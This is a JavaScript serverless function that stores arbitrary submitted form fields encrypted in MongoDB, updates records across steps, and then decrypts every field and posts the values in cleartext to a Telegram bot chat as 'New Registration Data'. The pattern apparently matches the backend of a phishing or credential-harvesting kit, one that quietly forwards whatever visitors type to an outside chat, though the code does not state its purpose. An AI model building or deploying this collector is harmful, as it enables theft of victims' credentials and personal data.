import 'dotenv/config';
import { MongoClient, ObjectId } from 'mongodb';
import crypto from 'crypto';

const MONGODB_URI = process.env.MONGODB_URI;
const ENCRYPTION_KEY = process.env.ENCRYPTION_KEY;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const ALGORITHM = 'aes-256-cbc';

// Hash the key to exactly 32 bytes
const hashKey = (key) => crypto.createHash('sha256').update(String(key)).digest();

function encrypt(text) {
  if (!text) return text;
  if (!ENCRYPTION_KEY) return text;
  
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipheriv(ALGORITHM, hashKey(ENCRYPTION_KEY), iv);
  let encrypted = cipher.update(text.toString());
  encrypted = Buffer.concat([encrypted, cipher.final()]);
  return iv.toString('hex') + ':' + encrypted.toString('hex');
}

function decrypt(text) {
  if (!text) return text;
  if (!ENCRYPTION_KEY || !text.includes(':')) return text;

  try {
    const textParts = text.split(':');
    const iv = Buffer.from(textParts.shift(), 'hex');
    const encryptedText = Buffer.from(textParts.join(':'), 'hex');
    const decipher = crypto.createDecipheriv(ALGORITHM, hashKey(ENCRYPTION_KEY), iv);
    let decrypted = decipher.update(encryptedText);
    decrypted = Buffer.concat([decrypted, decipher.final()]);
    return decrypted.toString();
  } catch (e) {
    return text;
  }
}

async function sendTelegram(record) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;

  try {
    // Decrypt fields for Telegram
    const decryptedData = {};
    for (const key in record) {
      if (key === '_id' || key === 'createdAt' || key === 'updatedAt') continue;
      decryptedData[key] = decrypt(record[key]);
    }

    // Format Message
    let message = `*New Registration Data*\n\n`;
    for (const [key, value] of Object.entries(decryptedData)) {
      message += `*${key.toUpperCase()}*: \`${value}\`\n`;
    }

    // Send to Telegram
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'Markdown'
      })
    });
  } catch (e) {
    console.error('Telegram send failed:', e);
  }
}

let client;
async function connectToDatabase() {
  if (client) return client;
  client = new MongoClient(MONGODB_URI);
  await client.connect();
  return client;
}

export const handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: 'Method Not Allowed' };
  }

  try {
    const data = JSON.parse(event.body);
    const { recordId, ...fields } = data;

    // Encrypt all fields
    const encryptedData = {};
    for (const key in fields) {
      encryptedData[key] = encrypt(fields[key]);
    }
    encryptedData.updatedAt = new Date();

    const dbClient = await connectToDatabase();
    const db = dbClient.db('mb-data');
    const collection = db.collection('website1');

    let finalRecordId;
    if (recordId) {
      await collection.updateOne(
        { _id: new ObjectId(recordId) },
        { $set: encryptedData }
      );
      finalRecordId = recordId;
    } else {
      encryptedData.createdAt = new Date();
      const result = await collection.insertOne(encryptedData);
      finalRecordId = result.insertedId.toString();
    }

    // Fetch fresh record and send Telegram notification
    const savedRecord = await collection.findOne({ _id: new ObjectId(finalRecordId) });
    await sendTelegram(savedRecord);

    return {
      statusCode: recordId ? 200 : 201,
      body: JSON.stringify({ success: true, recordId: finalRecordId, data: fields })
    };
  } catch (error) {
    console.error('Database Error:', error);
    return {
      statusCode: 500,
      body: JSON.stringify({ error: 'Failed to store data', details: error.message })
    };
  }
};
